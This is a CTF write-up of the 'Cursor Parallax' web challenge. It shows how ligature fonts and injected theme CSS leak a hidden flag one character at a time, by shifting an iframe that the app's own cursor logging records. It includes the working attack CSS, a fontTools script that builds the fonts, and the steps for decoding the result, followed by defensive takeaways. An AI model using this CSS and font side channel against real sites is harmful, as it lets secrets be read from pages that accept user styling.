---
title: "Font-width flag leak | BSides Algiers 2k26 Cursor Parallax writeup"
summary: "A challenge to read the flag one character at a time from a review page with scripts and outbound requests blocked. I turned the next character into a width with a ligature font and read it back from the cursor coordinates the app records itself."
comment: "Scripts and network requests are both blocked, and it still leaks through font widths and cursor coordinates. It's really fun how far you can get with CSS alone."
---

A writeup of "Cursor Parallax", a web challenge from BSides Algiers 2k26 CTF. A ligature font turns the flag's characters into a "width", and that width is read back from the cursor coordinates the app records itself.

> our editorial team swears the review workspace is airtight
> they took the scripting out and blocked every outbound request, so what is left to go wrong

- Connection: `https://web-cursor-parallax.challenges.bsides.shellmates.club` (studio) and `https://player-web-cursor-parallax.challenges.bsides.shellmates.club` (player)
- Files: `dist.zip` (the full FastAPI app: `app.py`, `player.py`, `bot.py`, `assets.py`, templates, `static/player.js`, and so on)
- Tags: web, css-injection, font-ligature, xs-leak, side-channel
- Flag: `shellmates{th3_curs0r_kn0ws_th3_w4y}`

## First look

An app where you register a video link, add a look (a theme CSS) plus fonts and images, and submit it for "review". A review bot then opens that page.

The review page (`templates/moderation.html`):

```html
<link rel="stylesheet" href="/static/moderation.css">
<link rel="stylesheet" href="/assets/theme/{{video.id}}.css">
...
<div class="review-workspace">
  <aside class="review-audit"><div class="audit-inner">
    <span class="audit-label">Audit reference</span>
    <span class="audit-mark">{{flag}}</span>
    <span class="audit-note">For internal review</span></div></aside>
  <action-text-attachment ... class="review-attachment">
    <iframe title="Submitted video" src="{{frame_url}}"></iframe>
  </action-text-attachment>
</div>
```

`/assets/theme/{{video.id}}.css` is the submitter's CSS, the content of `.audit-mark` is the flag, and the iframe holds the player from another origin.

The review page's CSP (the header that decides what may be loaded; `app.py` lines 392–397):

```
default-src 'none'; script-src 'none'; style-src 'self'; font-src 'self';
img-src 'self'; connect-src 'none'; ... frame-src <player>; form-action 'none'
```

The bot (`bot.py`) blocks all requests except to its own 2 origins, then does this:

```python
await page.goto(f'{BOT_ORIGIN}/moderation/{job_id}', wait_until='networkidle', timeout=15000)
await page.locator('action-text-attachment iframe').wait_for(state='visible', timeout=5000)
await page.mouse.move(146, 174)
await page.mouse.move(926, 463, steps=24)
await page.mouse.move(900, 466, steps=7)
await page.mouse.click(900, 466)          # always ends at page coordinates (900, 466)
```

The player (`static/player.js`) sends the cursor position inside the iframe to a logging endpoint:

```js
document.addEventListener('pointermove', ev => {
  pointerSample = {x: Math.round(ev.clientX), y: Math.round(ev.clientY)};   // coordinates inside the iframe
  clearTimeout(sampleTimer);
  sampleTimer = setTimeout(flushMotion, 70);     // send after 70 ms without movement
});
stage.addEventListener('click', ev => { clearTimeout(sampleTimer); flushMotion(); send('tap'); ... });
```

- Scripts cannot run. Nothing can be sent outside. All you have is **your own CSS** and **the fonts and images you upload**.
- The flag (`.audit-mark`) and the iframe sit in the same horizontal row (flex).
- The submitter can read the recorded coordinates at `/api/studio/videos/{id}/events.csv?job=<job>` (`app.py` lines 330–362). Even for review jobs, `load` and `move` are saved (`player.py` line 80).

## The hole

1. The **width** of the flag's characters decides where the left edge of the iframe to its right is.
2. The bot's cursor stops at a fixed page position (900, 466). The x the player records is the coordinate inside the iframe, so **recorded x = 900 − iframe left edge**. In other words, the width of the flag's characters is written back into the app's own log.
3. You can set the width freely with your own font. Fonts can be uploaded to `/studio/videos/{id}/assets`, and the check (`assets.py`) only confirms that "fontTools can read it and the required tables exist". It does not look inside **ligatures** (a font feature that replaces a set sequence of characters with a single glyph).

As the title says, this challenge reads the "parallax": the cursor's apparent position changes because the viewpoint (the iframe) shifts.

## Attack

### 1. Make a font whose width changes with "the next character"

- Make every glyph for printable ASCII (the 95 characters from 0x20 to 0x7e) width 0.
- Add 95 ligatures. Each replaces the sequence "known prefix + one candidate character" with a glyph whose width differs per candidate.
- The width is `(char code − 32 + 1) × 80` units. With 1em = 1000 units and a font size of 100px, that is **8px per character step** (space = 8px, `~` = 760px).

At first the prefix is `shellmates{`, so the rules look like this (glyph names are `c` + the char code in hex):

```
feature liga {
  sub c73 c68 c65 c6C c6C c6D c61 c74 c65 c73 c7B c20 by w0;    # "shellmates{ " → width 8px
  sub c73 c68 c65 c6C c6C c6D c61 c74 c65 c73 c7B c21 by w1;    # "shellmates{!" → width 16px
  ...
} liga;
```

The remaining characters that do not form a ligature have width 0, so the width of `.audit-mark` is decided only by "the next character".

### 2. Use the theme CSS so that iframe left edge = flag width

```css
@font-face{font-family:lk0;src:url(/assets/1203/lk0.ttf)}
html,body{overflow:hidden}
.review-workspace{position:fixed;left:0;top:0;padding:0;margin:0;max-width:none;width:6000px;height:800px;min-height:0;z-index:9999;gap:0}
.review-audit{padding:0;margin:0}.audit-inner{padding:0}
.audit-label,.audit-note{display:none}
.audit-mark{font-family:lk0;font-size:100px;line-height:28px;letter-spacing:0;font-variant-ligatures:normal;font-feature-settings:"liga" 1}
.review-attachment{flex:0 0 1200px;width:1200px;height:800px;border:0;box-shadow:none}
.review-attachment iframe{width:1200px;height:800px}
```

- Pin `.review-workspace` to the top-left of the screen and remove the padding, borders, and other labels. Now the iframe's left edge equals the width of `.audit-mark`.
- Enlarge the iframe to 1200×800. Even at the maximum width of 760px, the cursor (900, 466) stays inside the iframe (x = 140). It also fits the range the logging endpoint accepts (x from 0 to 1200, y from 0 to 900).
- `letter-spacing:0` is there because spacing out the characters stops ligatures from working.

### 3. Submit for review and read the coordinates

1. Upload the font (`POST /studio/videos/1203/assets`).
2. Save the theme (`POST /studio/videos/1203/theme`).
3. Submit for review (`POST /studio/videos/1203/submit`).
4. Wait for the job to become `done` at `GET /api/studio/videos/1203/reviews`.
5. Read `GET /api/studio/videos/1203/events.csv?job=<job>` and take `cursor_x` from `move`.

The bot never pauses for 70 ms while moving, so the only `move` left in the log was the last one, sent on the click.

Calculation:

```
width = 900 − cursor_x
char  = chr(32 + width / 8 − 1)
```

The first round gave `cursor_x = 220` and `cursor_y = 466`. Width = 900 − 220 = 680, 680 / 8 = 85, char code = 32 + 85 − 1 = 116 = `t`. y stays at 466 because the iframe's top edge is 0.

`cursor_x = 900` (width 0) is a sign that no ligature matched.

### 4. Repeat until `}` appears

Append the found character to the prefix, rebuild the font, and run the same steps. One review gives one character. There are 25 characters after `shellmates{`, so 25 reviews were enough (the limit is 80 per account).

## Script highlights

I built the font with fontTools' `FontBuilder` and added the ligatures with `addOpenTypeFeaturesFromString`.

```python
CHARS = [chr(c) for c in range(32, 127)]
STEP = 8  # px per character

def font(prefix):
    names = ['.notdef'] + ['c%02X' % ord(c) for c in CHARS] + ['w%d' % i for i in range(len(CHARS))]
    fb = FontBuilder(1000, isTTF=True)
    fb.setupGlyphOrder(names)
    fb.setupCharacterMap({ord(c): 'c%02X' % ord(c) for c in CHARS})
    empty = TTGlyphPen(None).glyph()
    fb.setupGlyf({n: empty for n in names})
    m = {n: (0, 0) for n in names}                       # normal characters have width 0
    for i in range(len(CHARS)):
        m['w%d' % i] = ((i + 1) * STEP * 10, 0)          # only ligature glyphs have width
    fb.setupHorizontalMetrics(m)
    ...
    pre = ' '.join('c%02X' % ord(c) for c in prefix)
    rules = '\n'.join('sub %s c%02X by w%d;' % (pre, ord(c), i) for i, c in enumerate(CHARS))
    addOpenTypeFeaturesFromString(fb.font,
        'languagesystem DFLT dflt; languagesystem latn dflt;\nfeature liga {\n%s\n} liga;' % rules)
```

The reading side:

```python
x = mv[0][0]            # the CSV is newest first; the first row is the last position (page x = 900)
w = 900 - x
c = CHARS[w // STEP - 1]
```

I alternated the font file name and `font-family` between `lk0` and `lk1` each round (so the previous round's font would not be reused).

## Output

The state the script saved (`state.json`, with the password and cookie removed):

```
{'user': 'cp_a3fdb082de', 'vid': 1203, 'known': 'shellmates{th3_curs0r_kn0ws_th3_w4y}'}
```

I did not keep the per-round output (job IDs and `cursor_x`) in a file.

I submitted the flag and it was correct.

## Pitfalls

- I did not get badly stuck. The very first round gave `cursor_x = 220`, a multiple of 8, so I knew the position math was right.
- I was careful about two things.
  - If a character is missing from the font, it is drawn with a fallback font and the width goes off. So I included every printable ASCII character as a width-0 glyph.
  - If you do not remove the original CSS border (`border:2px`) and padding, things shift by a few px. An 8px step can absorb that, but removing them makes the math match exactly.

## Takeaways

- Even with "no scripts and no outbound requests", you can get information out if **the layout can change** and **the app itself records something**. The leak does not have to go to an external server.
- A ligature font can turn "the content of characters" into "width". If you fix the prefix and turn only the next character into width, you also learn the order (just summing per-character widths tells you what is included, but not the order).
- Placing a secret string in the same row as a box whose content the submitter controls (an iframe, for example) turns position shifts into a leak. If you let users upload fonts, strip the substitution tables such as ligatures (GSUB), or do not apply the submitter's CSS or fonts to elements that hold secrets.
